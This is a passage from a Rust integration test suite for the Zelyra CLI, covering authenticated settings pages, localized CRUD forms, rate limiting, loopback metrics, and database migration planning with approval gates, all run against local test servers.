        .args(["package", "lock", source.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        lock.status.success(),
        "{}",
        String::from_utf8_lossy(&lock.stderr)
    );

    let address = format!("127.0.0.1:{}", free_test_port());
    let mut server = Command::new(binary())
        .args(["serve", source.to_str().unwrap(), &address])
        .env("ZELYRA_AUTH_TOKEN", "module-settings-test-token")
        .env("ZELYRA_AUTH_PERMISSIONS", "settings.manage,auth.manage")
        .env("ZELYRA_ALLOWED_HOSTS", "localhost")
        .stdout(Stdio::null())
        .stderr(Stdio::piped())
        .spawn()
        .expect("Zelyra server should start");

    let send_request = |authorization: Option<&str>| -> Result<String, String> {
        let socket_address: SocketAddr = address
            .parse()
            .map_err(|error| format!("invalid test server address: {error}"))?;
        for _ in 0..50 {
            if let Ok(mut stream) =
                TcpStream::connect_timeout(&socket_address, Duration::from_millis(100))
            {
                stream
                    .set_read_timeout(Some(Duration::from_secs(2)))
                    .map_err(|error| error.to_string())?;
                let authorization = authorization
                    .map(|token| format!("Authorization: Bearer {token}\r\n"))
                    .unwrap_or_default();
                stream
                    .write_all(
                        format!(
                            "GET /__zelyra/module-settings HTTP/1.1\r\nHost: localhost\r\n{authorization}Connection: close\r\n\r\n"
                        )
                        .as_bytes(),
                    )
                    .map_err(|error| error.to_string())?;
                let mut response = String::new();
                stream
                    .read_to_string(&mut response)
                    .map_err(|error| error.to_string())?;
                if !response.is_empty() {
                    return Ok(response);
                }
            }
            std::thread::sleep(Duration::from_millis(40));
        }
        Err("Zelyra server did not answer before the test timeout".into())
    };

    let result = (|| {
        let denied = send_request(None)?;
        if !denied.starts_with("HTTP/1.1 401") {
            return Err(format!(
                "unauthenticated settings request was not rejected: {denied}"
            ));
        }
        let authorized = send_request(Some("module-settings-test-token"))?;
        if !authorized.starts_with("HTTP/1.1 200")
            || !authorized.contains("Module settings")
            || !authorized.contains("value=\"EUR\"")
        {
            return Err(format!(
                "authenticated settings page was not rendered: {authorized}"
            ));
        }
        let page_body = authorized
            .split_once("\r\n\r\n")
            .map(|(_, body)| body)
            .ok_or_else(|| "settings response had no body separator".to_owned())?;
        let input_value = |name: &str| -> Result<&str, String> {
            let marker = format!("name=\"{name}\" value=\"");
            page_body
                .split_once(&marker)
                .and_then(|(_, value)| value.split_once('"'))
                .map(|(value, _)| value)
                .ok_or_else(|| format!("settings page omitted hidden field {name}"))
        };
        let csrf = input_value("_zelyra_csrf")?;
        let revision = input_value("revision")?;
        let post_body = format!(
            "_zelyra_csrf={csrf}&revision={revision}&package_path=packages%2Fsettings_demo&name=currency&value=USD"
        );
        let socket_address: SocketAddr = address
            .parse()
            .map_err(|error| format!("invalid test server address: {error}"))?;
        let mut stream = TcpStream::connect_timeout(&socket_address, Duration::from_secs(1))
            .map_err(|error| error.to_string())?;
        stream
            .set_read_timeout(Some(Duration::from_secs(2)))
            .map_err(|error| error.to_string())?;
        stream
            .write_all(
                format!(
                    "POST /__zelyra/module-settings HTTP/1.1\r\nHost: localhost\r\nOrigin: http://localhost\r\nAuthorization: Bearer module-settings-test-token\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{post_body}",
                    post_body.len()
                )
                .as_bytes(),
            )
            .map_err(|error| error.to_string())?;
        let mut saved = String::new();
        stream
            .read_to_string(&mut saved)
            .map_err(|error| error.to_string())?;
        if !saved.starts_with("HTTP/1.1 303") {
            return Err(format!("authorized settings update failed: {saved}"));
        }
        let reloaded = send_request(Some("module-settings-test-token"))?;
        if !reloaded.contains("value=\"USD\"") {
            return Err(format!("saved setting was not reloaded: {reloaded}"));
        }
        Ok::<_, String>(())
    })();
    let _ = server.kill();
    let _ = server.wait();
    let mut server_stderr = String::new();
    if let Some(mut stderr) = server.stderr.take() {
        let _ = stderr.read_to_string(&mut server_stderr);
    }
    fs::remove_dir_all(directory).unwrap();
    result.unwrap_or_else(|error| panic!("{error}\nserver stderr: {server_stderr}"));
}

#[test]
fn serve_generated_crud_forms_use_project_catalogs_in_german_and_english() {
    let directory = temporary_directory("serve-crud-project-catalogs");
    fs::create_dir_all(directory.join("locales")).unwrap();
    let source = directory.join("main.zyl");
    fs::write(
        &source,
        r#"database main {
    engine: mariadb
}

table customers {
    id: Id primary auto
    name: String(100) required
}

crud Customer -> customers {
    list {
        name
    }
}
"#,
    )
    .unwrap();
    fs::write(
        directory.join("locales/en.json"),
        r#"{
            "form.create_title": "Add {field} to the directory",
            "form.create_submit": "Save English customer",
            "identifier.name": "English display name"
        }"#,
    )
    .unwrap();
    fs::write(
        directory.join("locales/de.json"),
        r#"{
            "form.create_title": "{field} zum Verzeichnis hinzufügen",
            "form.create_submit": "Kunden speichern",
            "identifier.name": "Deutscher Anzeigename"
        }"#,
    )
    .unwrap();

    let render_form = |language: &str| {
        let port = free_test_port();
        let address = format!("127.0.0.1:{port}");
        let mut server = Command::new(binary())
            .args(["serve", source.to_str().unwrap(), &address])
            .env("ZELYRA_LANGUAGE", language)
            .env("ZELYRA_LEVEL", "work")
            .env_remove("DATABASE_URL")
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .expect("Zelyra server should start");

        let response = (|| {
            let socket_address: SocketAddr = address
                .parse()
                .map_err(|error| format!("invalid test server address: {error}"))?;
            for _ in 0..50 {
                if let Ok(mut stream) =
                    TcpStream::connect_timeout(&socket_address, Duration::from_millis(100))
                {
                    stream
                        .set_read_timeout(Some(Duration::from_secs(2)))
                        .map_err(|error| error.to_string())?;
                    stream
                        .write_all(b"GET /customers/new HTTP/1.1\r\nHost: localhost\r\n\r\n")
                        .map_err(|error| error.to_string())?;
                    let mut response = String::new();
                    stream
                        .read_to_string(&mut response)
                        .map_err(|error| error.to_string())?;
                    if !response.is_empty() {
                        return Ok(response);
                    }
                }
                std::thread::sleep(Duration::from_millis(40));
            }
            Err("Zelyra server did not answer before the test timeout".to_owned())
        })();
        let _ = server.kill();
        let _ = server.wait();
        response.unwrap_or_else(|error| panic!("{error}"))
    };

    let english = render_form("en");
    let german = render_form("de");
    fs::remove_dir_all(&directory).unwrap();

    assert!(english.starts_with("HTTP/1.1 200 OK"), "{english}");
    assert!(
        english.contains("Add Customer to the directory"),
        "{english}"
    );
    assert!(english.contains("English display name"), "{english}");
    assert!(english.contains("Save English customer"), "{english}");
    assert!(german.starts_with("HTTP/1.1 200 OK"), "{german}");
    assert!(
        german.contains("Kunde zum Verzeichnis hinzufügen"),
        "{german}"
    );
    assert!(german.contains("Deutscher Anzeigename"), "{german}");
    assert!(german.contains("Kunden speichern"), "{german}");
}

#[test]
fn generated_mariadb_business_starter_localizes_and_protects_crud_without_database() {
    const TEST_TOKEN: &str = "zelyra-business-e2e-test-token";

    let directory = temporary_directory("business-starter-localized-auth");
    let scaffold = run(&[
        "new",
        directory.to_str().unwrap(),
        "--template",
        "mariadb-business",
    ]);
    assert!(
        scaffold.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&scaffold.stdout),
        String::from_utf8_lossy(&scaffold.stderr)
    );
    let source = directory.join("main.zyl");
    // `serve` now honors project database settings from `.env`. This test is
    // specifically about static/authenticated routes without a configured DB.
    fs::write(
        directory.join(".env"),
        "# database intentionally unavailable\n",
    )
    .unwrap();
    let check = run(&["check", source.to_str().unwrap()]);
    assert!(
        check.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&check.stdout),
        String::from_utf8_lossy(&check.stderr)
    );

    fs::create_dir_all(directory.join("locales")).unwrap();
    fs::write(
        directory.join("locales/en.json"),
        r#"{
            "form.create_title": "Add {field} to the workspace",
            "form.create_submit": "Save customer profile",
            "identifier.name": "Customer display label",
            "error.authentication_required": "English access check required"
        }"#,
    )
    .unwrap();
    fs::write(
        directory.join("locales/de.json"),
        r#"{
            "form.create_title": "{field} zum Arbeitsbereich hinzufügen",
            "form.create_submit": "Kundenprofil speichern",
            "identifier.name": "Anzeigename des Kunden",
            "error.authentication_required": "Deutsche Anmeldung erforderlich"
        }"#,
    )
    .unwrap();

    let run_requests = |language: &str, requests: &[(&str, Option<&str>)]| {
        let port = free_test_port();
        let address = format!("127.0.0.1:{port}");
        let mut server = Command::new(binary())
            .args(["serve", source.to_str().unwrap(), &address])
            .env("ZELYRA_LANGUAGE", language)
            .env("ZELYRA_LEVEL", "work")
            .env("ZELYRA_AUTH_TOKEN", TEST_TOKEN)
            .env("ZELYRA_AUTH_PERMISSIONS", "customers.create")
            .env_remove("DATABASE_URL")
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::piped())
            .spawn()
            .expect("Zelyra business server should start");

        let responses = (|| {
            let socket_address: SocketAddr = address
                .parse()
                .map_err(|error| format!("invalid test server address: {error}"))?;
            let mut responses = Vec::with_capacity(requests.len());
            for (path, token) in requests {
                let authorization = token
                    .map(|token| format!("Authorization: Bearer {token}\r\n"))
                    .unwrap_or_default();
                let mut response = None;
                for _ in 0..50 {
                    if let Ok(mut stream) =
                        TcpStream::connect_timeout(&socket_address, Duration::from_millis(100))
                    {
                        stream
                            .set_read_timeout(Some(Duration::from_secs(2)))
                            .map_err(|error| error.to_string())?;
                        let request = format!(
                            "GET {path} HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n{authorization}\r\n"
                        );
                        stream
                            .write_all(request.as_bytes())
                            .map_err(|error| error.to_string())?;
                        let mut response_text = String::new();
                        stream
                            .read_to_string(&mut response_text)
                            .map_err(|error| error.to_string())?;
                        if !response_text.is_empty() {
                            response = Some(response_text);
                            break;
                        }
                    }
                    std::thread::sleep(Duration::from_millis(40));
                }
                responses.push(response.ok_or_else(|| {
                    "Zelyra business server did not answer before the test timeout".to_owned()
                })?);
            }
            Ok::<_, String>(responses)
        })();
        let _ = server.kill();
        let output = server
            .wait_with_output()
            .expect("collect business server output");
        responses.unwrap_or_else(|error| {
            panic!(
                "{error}; server exit: {}; stderr: {}",
                output.status,
                String::from_utf8_lossy(&output.stderr)
            )
        })
    };

    let english = run_requests(
        "en",
        &[
            ("/customers/new", None),
            ("/customers/new", Some(TEST_TOKEN)),
            ("/api/customers/1", Some(TEST_TOKEN)),
        ],
    );
    let german = run_requests(
        "de",
        &[
            ("/customers/new", None),
            ("/customers/new", Some(TEST_TOKEN)),
            ("/api/customers/1", Some(TEST_TOKEN)),
        ],
    );
    fs::remove_dir_all(&directory).unwrap();

    assert!(english[0].starts_with("HTTP/1.1 401 "), "{}", english[0]);
    assert!(english[0].contains("English access check required"));
    assert!(english[1].starts_with("HTTP/1.1 200 "));
    assert!(
        english[1].contains("Add Customer to the workspace"),
        "{}",
        english[1]
    );
    assert!(english[1].contains("Customer display label"));
    assert!(english[1].contains("Save customer profile"));
    assert!(english[2].starts_with("HTTP/1.1 403 "));

    assert!(german[0].starts_with("HTTP/1.1 401 "));
    assert!(german[0].contains("Deutsche Anmeldung erforderlich"));
    assert!(german[1].starts_with("HTTP/1.1 200 "));
    assert!(
        german[1].contains("Kunde zum Arbeitsbereich hinzufügen"),
        "{}",
        german[1]
    );
    assert!(german[1].contains("Anzeigename des Kunden"));
    assert!(german[1].contains("Kundenprofil speichern"));
    assert!(german[2].starts_with("HTTP/1.1 403 "));
    for response in english.iter().chain(&german) {
        assert!(!response.contains(TEST_TOKEN));
    }
}

#[test]
fn generated_api_metadata_and_rate_limit_reach_http_clients() {
    let directory = temporary_directory("api-metadata-rate-limit");
    fs::create_dir_all(&directory).unwrap();
    let source = directory.join("main.zyl");
    fs::write(
        &source,
        r#"
            api GET "/health" {
                version "v1"
                deprecated
                rate_limit 2 per 60
                handler health
                output String
            }

            fn health() -> String { return "ok" }
            fn main() { }
        "#,
    )
    .unwrap();

    let port = free_test_port();
    let address = format!("127.0.0.1:{port}");
    let mut server = Command::new(binary())
        .args(["serve", source.to_str().unwrap(), &address])
        .env("ZELYRA_LEVEL", "work")
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("Zelyra API server should start");

    let responses = (|| {
        let socket_address: SocketAddr = address
            .parse()
            .map_err(|error| format!("invalid test server address: {error}"))?;
        let mut responses = Vec::new();
        for index in 1..=3 {
            let mut result = None;
            for _ in 0..50 {
                let attempt = (|| {
                    let mut stream =
                        TcpStream::connect_timeout(&socket_address, Duration::from_millis(100))?;
                    stream.set_read_timeout(Some(Duration::from_secs(2)))?;
                    stream
                        .write_all(
                            format!(
                                "GET /health HTTP/1.1\r\nHost: localhost\r\nX-Request-ID: test-{index}\r\n\r\n"
                            )
                            .as_bytes(),
                        )?;
                    let mut response = String::new();
                    stream.read_to_string(&mut response)?;
                    Ok::<_, std::io::Error>(response)
                })();
                match attempt {
                    Ok(response) if !response.is_empty() => {
                        result = Some(response);
                        break;
                    }
                    Ok(_) => {}
                    Err(error)
                        if matches!(
                            error.kind(),
                            std::io::ErrorKind::ConnectionRefused
                                | std::io::ErrorKind::ConnectionReset
                                | std::io::ErrorKind::ConnectionAborted
                                | std::io::ErrorKind::TimedOut
                                | std::io::ErrorKind::WouldBlock
                                | std::io::ErrorKind::UnexpectedEof
                                | std::io::ErrorKind::BrokenPipe
                        ) => {}
                    Err(error) => return Err(error.to_string()),
                }
                std::thread::sleep(Duration::from_millis(40));
            }
            responses.push(result.ok_or_else(|| {
                "Zelyra API server did not answer before the test timeout".to_owned()
            })?);
        }
        Ok::<_, String>(responses)
    })();
    let _ = server.kill();
    let _ = server.wait();
    fs::remove_dir_all(&directory).unwrap();

    let responses = responses.unwrap_or_else(|error| panic!("{error}"));
    assert!(
        responses[0].starts_with("HTTP/1.1 200 OK"),
        "{}",
        responses[0]
    );
    assert!(
        responses[1].starts_with("HTTP/1.1 200 OK"),
        "{}",
        responses[1]
    );
    assert!(
        responses[2].starts_with("HTTP/1.1 429 Too Many Requests"),
        "{}",
        responses[2]
    );
    for (index, response) in responses.iter().enumerate() {
        assert!(response.contains("X-Zelyra-API-Version: v1\r\n"));
        assert!(response.contains("X-Zelyra-API-Deprecated: true\r\n"));
        assert!(response.contains(&format!("X-Request-ID: test-{}\r\n", index + 1)));
    }
    assert!(responses[2].contains("Retry-After: "));
}

#[test]
fn serve_rejects_routes_that_conflict_with_the_project_theme_asset() {
    let directory = temporary_directory("serve-theme-route-conflict");
    fs::create_dir_all(&directory).unwrap();
    let source = directory.join("main.zyl");
    fs::write(
        &source,
        r#"page "/__zelyra/theme.css" {
    html { <main>Conflicting route</main> }
}
"#,
    )
    .unwrap();
    fs::write(directory.join("zelyra.theme.css"), "/* project theme */\n").unwrap();

    let output = Command::new(binary())
        .args(["serve", source.to_str().unwrap(), "127.0.0.1:0"])
        .output()
        .expect("Zelyra CLI should run");
    fs::remove_dir_all(&directory).unwrap();

    assert!(!output.status.success());
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        stderr.contains("E-THEME-002"),
        "unexpected stderr: {stderr}"
    );
    assert!(stderr.contains("/__zelyra/theme.css"));
}

#[test]
fn check_rejects_routes_that_shadow_the_builtin_liveness_endpoint() {
    let source = temporary_source(
        "health-route-conflict",
        r#"page "/__zelyra/health/live" {
    html { <main>Conflicting route</main> }
}
"#,
    );

    let output = run(&["check", source.to_str().unwrap()]);
    let _ = fs::remove_file(&source);
    let _ = fs::remove_dir(source.parent().unwrap());

    assert!(!output.status.success());
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(stderr.contains("E-WEB-005"), "unexpected stderr: {stderr}");
    assert!(stderr.contains("/__zelyra/health/live"));
}

#[test]
fn local_metrics_are_disabled_by_default_and_require_the_loopback_setting() {
    let directory = temporary_directory("local-metrics");
    fs::create_dir_all(&directory).unwrap();
    let source = directory.join("main.zyl");
    fs::write(
        &source,
        "page \"/\" { html { <main>Metrics test</main> } }\n",
    )
    .unwrap();
    fs::write(directory.join(".env"), "ZELYRA_METRICS=loopback\n").unwrap();
    let request_metrics = |address: &str| -> Result<String, String> {
        let socket_address: SocketAddr = address
            .parse()
            .map_err(|error| format!("invalid test server address: {error}"))?;
        for _ in 0..50 {
            if let Ok(mut stream) =
                TcpStream::connect_timeout(&socket_address, Duration::from_millis(100))
            {
                stream
                    .set_read_timeout(Some(Duration::from_secs(2)))
                    .map_err(|error| error.to_string())?;
                stream
                    .write_all(
                        b"GET /__zelyra/metrics HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n",
                    )
                    .map_err(|error| error.to_string())?;
                let mut response = String::new();
                stream
                    .read_to_string(&mut response)
                    .map_err(|error| error.to_string())?;
                if !response.is_empty() {
                    return Ok(response);
                }
            }
            std::thread::sleep(Duration::from_millis(40));
        }
        Err("Zelyra server did not answer before the test timeout".into())
    };

    let address = format!("127.0.0.1:{}", free_test_port());
    let mut default_server = Command::new(binary())
        .args(["serve", source.to_str().unwrap(), &address])
        .env_remove("ZELYRA_METRICS")
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("Zelyra server should start with default metrics settings");
    let default_result = request_metrics(&address);
    let _ = default_server.kill();
    let _ = default_server.wait();

    let mut enabled_server = Command::new(binary())
        .args(["serve", source.to_str().unwrap(), &address])
        .env("ZELYRA_METRICS", "loopback")
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("Zelyra server should start with loopback metrics enabled");
    let enabled_result = request_metrics(&address);
    let _ = enabled_server.kill();
    let _ = enabled_server.wait();

    let invalid_setting = Command::new(binary())
        .args(["serve", source.to_str().unwrap(), &address])
        .env("ZELYRA_METRICS", "public")
        .output()
        .expect("Zelyra CLI should reject unsupported metrics settings");
    fs::remove_dir_all(directory).unwrap();

    let default_response = default_result.expect("default metrics request should complete");
    assert!(
        default_response.starts_with("HTTP/1.1 404"),
        "{default_response}"
    );
    let enabled_response = enabled_result.expect("enabled metrics request should complete");
    assert!(
        enabled_response.starts_with("HTTP/1.1 200"),
        "{enabled_response}"
    );
    assert!(enabled_response.contains("zelyra_web_dispatched_requests_total 1"));
    assert!(!enabled_response.contains("/__zelyra/metrics\""));
    assert!(!invalid_setting.status.success());
    let stderr = String::from_utf8_lossy(&invalid_setting.stderr);
    assert!(
        stderr.contains("E-CONFIG-001"),
        "unexpected stderr: {stderr}"
    );
}

#[test]
fn serve_reports_invalid_project_locale_catalog_without_echoing_contents() {
    let directory = temporary_directory("serve-invalid-locale");
    fs::create_dir_all(directory.join("locales")).unwrap();
    let source = directory.join("main.zyl");
    fs::write(&source, "fn main() { print(\"ok\") }\n").unwrap();
    fs::write(
        directory.join("locales/en.json"),
        r#"{"custom.title":"PRIVATE_SENTINEL", bad-json}"#,
    )
    .unwrap();

    let output = run(&["serve", source.to_str().unwrap(), "127.0.0.1:0"]);
    fs::remove_dir_all(&directory).unwrap();

    assert_eq!(output.status.code(), Some(1));
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(stderr.contains("E-I18N-001"));
    assert!(stderr.contains("locales/en.json"));
    assert!(!stderr.contains("PRIVATE_SENTINEL"));
    assert!(output.stdout.is_empty());
}

#[test]
fn db_create_emits_checked_schema_ddl_without_connecting_to_a_database() {
    let output = run(&[
        "db",
        "create",
        example("machine_management_sqlite.zyl").to_str().unwrap(),
    ]);
    assert!(
        output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains("CREATE TABLE"));
    assert!(stdout.contains("departments"));
    assert!(stdout.contains("machines"));
    assert!(output.stderr.is_empty());
}

#[test]
fn db_schema_errors_keep_the_imported_source_file_and_span() {
    let (directory, entry) = temporary_project_source(
        "schema-error-source",
        "import \"src/schema.zyl\" as schema\nfn main() {}\n",
    );
    fs::create_dir_all(directory.join("src")).unwrap();
    fs::write(
        directory.join("src/schema.zyl"),
        "table broken {\n    id: Id primary auto\n    id: Id primary auto\n}\n",
    )
    .unwrap();

    let output = run(&["db", "create", entry.to_str().unwrap()]);

    assert_eq!(output.status.code(), Some(1));
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(stderr.contains("E-DB-001"), "{stderr}");
    assert!(stderr.contains("src/schema.zyl"), "{stderr}");
    assert!(stderr.contains(":3:"), "{stderr}");
    assert!(!stderr.contains("main.zyl"), "{stderr}");
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn db_plan_json_emits_a_stable_versioned_fingerprint_and_approval_gate() {
    let directory = temporary_directory("migration-plan-json");
    fs::create_dir_all(&directory).unwrap();
    let database_path = directory.join("current.sqlite");
    let database_url = format!("sqlite://{}", database_path.display());
    zelyra_database::apply_sqlite(
        &database_url,
        "CREATE TABLE customers (id INTEGER PRIMARY KEY AUTOINCREMENT);",
    )
    .unwrap();
    let source = temporary_source(
        "migration-plan-json",
        "database main { engine: sqlite database: \"zelyra_test\" }\ntable customers { id: Id primary auto name: String(30) required }\n",
    );
    let run_plan = || {
        Command::new(binary())
            .args(["db", "plan", source.to_str().unwrap(), "--format=json"])
            .env("DATABASE_URL", &database_url)
            .env_remove("ZELYRA_DATABASE_MAIN_URL")
            .output()
            .unwrap()
    };
    let first = run_plan();
    let second = run_plan();
    assert!(
        first.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&first.stdout),
        String::from_utf8_lossy(&first.stderr)
    );
    assert_eq!(first.stdout, second.stdout);
    assert!(!String::from_utf8_lossy(&first.stdout).contains(database_path.to_str().unwrap()));
    let document: serde_json::Value = serde_json::from_slice(&first.stdout).unwrap();
    assert_eq!(document["format"], "zelyra.schema-plan/v1");
    assert_eq!(document["backend"], "sqlite");
    assert_eq!(document["drift"], "present");
    assert!(document["requires_operator_approval"].as_bool().unwrap());
    assert_eq!(document["rollback"]["generated"], true);
    assert!(document["rollback"]["plan_id"]
        .as_str()
        .unwrap()
        .starts_with("sha256:"));
    assert_eq!(document["rollback"]["requires_verified_backup"], true);
    assert_eq!(document["rollback"]["safe_to_apply_automatically"], false);
    assert_eq!(document["rollback"]["changes"][0]["risk"], "destructive");
    assert_eq!(document["automatic_retries"], false);
    assert!(document["plan_id"].as_str().unwrap().starts_with("sha256:"));
    assert_eq!(
        document["current_schema_sha256"].as_str().unwrap().len(),
        64
    );
    assert_eq!(
        document["desired_schema_sha256"].as_str().unwrap().len(),
        64
    );
    fs::remove_file(&source).unwrap();
    fs::remove_dir_all(source.parent().unwrap()).unwrap();
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn db_plan_zero_downtime_is_versioned_deterministic_and_read_only() {
    let (directory, source) = temporary_project_source(
        "zero-downtime-plan",
        "table customers { id: Id primary auto name: String(30) required }\nfn main() {}\n",
    );
    let run_plan = || {
        Command::new(binary())
            .args([
                "db",
                "plan",
                source.to_str().unwrap(),
                "--zero-downtime",
                "--format=json",
            ])
            .env_remove("DATABASE_URL")
            .env_remove("ZELYRA_DATABASE_MAIN_URL")
            .output()
            .unwrap()
    };
    let first = run_plan();
    let second = run_plan();
    assert!(
        first.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&first.stdout),
        String::from_utf8_lossy(&first.stderr)
    );
    assert_eq!(first.stdout, second.stdout);
    let plan: serde_json::Value = serde_json::from_slice(&first.stdout).unwrap();
    assert_eq!(plan["format"], "zelyra.zero-downtime-plan/v1");
    assert_eq!(plan["backend"], "mariadb");
    assert_eq!(plan["execution"], "planning_only");
    assert_eq!(plan["phases"][0]["name"], "expand");
    assert_eq!(plan["phases"][0]["actions"][0]["kind"], "create_table");
    assert!(plan["unsupported"].as_array().unwrap().is_empty());
    assert!(plan["plan_id"].as_str().unwrap().starts_with("sha256:"));
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn db_plan_zero_downtime_marks_unsupported_database_backends_without_applying() {
    let directory = temporary_directory("zero-downtime-unsupported-backend");
    fs::create_dir_all(&directory).unwrap();
    let database_path = directory.join("current.sqlite");
    let database_url = format!("sqlite://{}", database_path.display());
    zelyra_database::apply_sqlite(
        &database_url,
        "CREATE TABLE customers (id INTEGER PRIMARY KEY AUTOINCREMENT);",
    )
    .unwrap();
    let source = temporary_source(
        "zero-downtime-unsupported-backend",
        "database main { engine: sqlite database: \"zelyra_test\" }\ntable customers { id: Id primary auto name: String(30) required }\n",
    );
    let output = Command::new(binary())
        .args([
            "db",
            "plan",
            source.to_str().unwrap(),
            "--zero-downtime",
            "--format=json",
        ])
        .env("DATABASE_URL", &database_url)
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .output()
        .unwrap();
    assert!(
        output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    let plan: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(plan["backend"], "sqlite");
    assert!(plan["unsupported"].as_array().unwrap().iter().any(|entry| {
        entry["reason"]
            .as_str()
            .unwrap_or_default()
            .contains("only for MariaDB and PostgreSQL")
    }));
    assert!(String::from_utf8_lossy(&output.stdout).contains("planning_only"));
    assert_eq!(
        zelyra_database::inspect_sqlite(&database_url)
            .unwrap()
            .tables[0]
            .columns
            .len(),
        1,
        "planning must not add the declared column"
    );
    fs::remove_dir_all(directory).unwrap();
}

#[test]
#[ignore = "requires ZELYRA_TEST_DATABASE_URL pointing to a disposable MariaDB or PostgreSQL database"]
fn zero_downtime_migration_phases_resume_and_require_contract_confirmation() {
    use std::time::{SystemTime, UNIX_EPOCH};

    let admin_url = std::env::var("ZELYRA_TEST_DATABASE_URL")
        .expect("integration test requires ZELYRA_TEST_DATABASE_URL");
    let postgres = zelyra_database::is_postgres_url(&admin_url);
    let engine = if postgres { "postgres" } else { "mariadb" };
    let backend = if postgres {
        zelyra_database::Backend::Postgres
    } else {
        zelyra_database::Backend::MariaDb
    };
    let suffix = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_nanos()
        % 1_000_000_000;
    let database_name = format!("zelyra_zdt_{}_{}", std::process::id(), suffix);
    let create_database = if postgres {
        format!("CREATE DATABASE \"{database_name}\"")
    } else {
        format!("CREATE DATABASE `{database_name}`")
    };
    if postgres {
        zelyra_database::query_postgres(&admin_url, &create_database).unwrap();
    } else {
        zelyra_database::query_mariadb(&admin_url, &create_database).unwrap();
    }
    let _database_guard = TemporaryDatabase {
        admin_url: admin_url.clone(),
        name: database_name.clone(),
        postgres,
    };
    let database_url = database_url_with_name(&admin_url, &database_name);
    let table = format!("zelyra_zdt_{}_{}", std::process::id(), suffix);
    let quoted_table = if postgres {
        format!("\"{table}\"")
    } else {
        format!("`{table}`")
    };
    let seeded_rows = (1..=55_000)
        .map(|row| format!("('row-{row}')"))
        .collect::<Vec<_>>()
        .join(",");
    let initialize = format!(
        "CREATE TABLE {quoted_table} (id VARCHAR(64) NOT NULL PRIMARY KEY); INSERT INTO {quoted_table} (id) VALUES {seeded_rows};"
    );
    if postgres {
        zelyra_database::apply_postgres(&database_url, &initialize).unwrap();
    } else {
        zelyra_database::apply_mariadb(&database_url, &initialize).unwrap();
    }
    let source = temporary_source(
        "zero-downtime-live-migration",
        &format!(
            "database main {{ engine: {engine} database: \"{database_name}\" }}\ntable {table} {{ id: String(64) required primary status: String(20) required default \"active\" }}\n"
        ),
    );
    let arguments = |phase: &str, plan_id: &str| {
        vec![
            "db".to_owned(),
            "apply".to_owned(),
            source.to_string_lossy().into_owned(),
            "--zero-downtime".to_owned(),
            "--phase".to_owned(),
            phase.to_owned(),
            "--plan-id".to_owned(),
            plan_id.to_owned(),
        ]
    };
    let run = |args: &[String]| {
        Command::new(binary())
            .args(args)
            .env("DATABASE_URL", &database_url)
            .env_remove("ZELYRA_DATABASE_MAIN_URL")
            .output()
            .unwrap()
    };
    let plan_output = Command::new(binary())
        .args([
            "db",
            "plan",
            source.to_str().unwrap(),
            "--zero-downtime",
            "--format=json",
        ])
        .env("DATABASE_URL", &database_url)
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .output()
        .unwrap();
    assert!(
        plan_output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&plan_output.stdout),
        String::from_utf8_lossy(&plan_output.stderr)
    );
    let plan: serde_json::Value = serde_json::from_slice(&plan_output.stdout).unwrap();
    let plan_id = plan["plan_id"].as_str().unwrap();
    assert!(plan["unsupported"].as_array().unwrap().is_empty());

    let bad_plan_id = format!("sha256:{}", "0".repeat(64));
    let bad_plan = arguments("expand", &bad_plan_id);
    let refused = run(&bad_plan);
    assert_eq!(refused.status.code(), Some(1));
    assert!(
        String::from_utf8_lossy(&refused.stderr).contains("reviewed zero-downtime plan id"),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&refused.stdout),
        String::from_utf8_lossy(&refused.stderr)
    );
    let history_table_count_query = if postgres {
        "SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='public' AND table_name='_zelyra_zero_downtime_migrations'"
    } else {
        "SELECT COUNT(*) FROM information_schema.TABLES WHERE TABLE_SCHEMA=DATABASE() AND TABLE_NAME='_zelyra_zero_downtime_migrations'"
    };
    let history_table_count = if postgres {
        zelyra_database::query_postgres(&database_url, history_table_count_query).unwrap()
    } else {
        zelyra_database::query_mariadb(&database_url, history_table_count_query).unwrap()
    };
    assert_eq!(
        history_table_count.trim(),
        "0",
        "wrong plan id must not mutate the database"
    );

    let expand = arguments("expand", plan_id);
    let expanded = run(&expand);
    assert!(
        expanded.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&expanded.stdout),
        String::from_utf8_lossy(&expanded.stderr)
    );
    let expanded_schema = match backend {
        zelyra_database::Backend::Postgres => {
            zelyra_database::inspect_postgres(&database_url).unwrap()
        }
        zelyra_database::Backend::MariaDb => {
            zelyra_database::inspect_mariadb(&database_url).unwrap()
        }
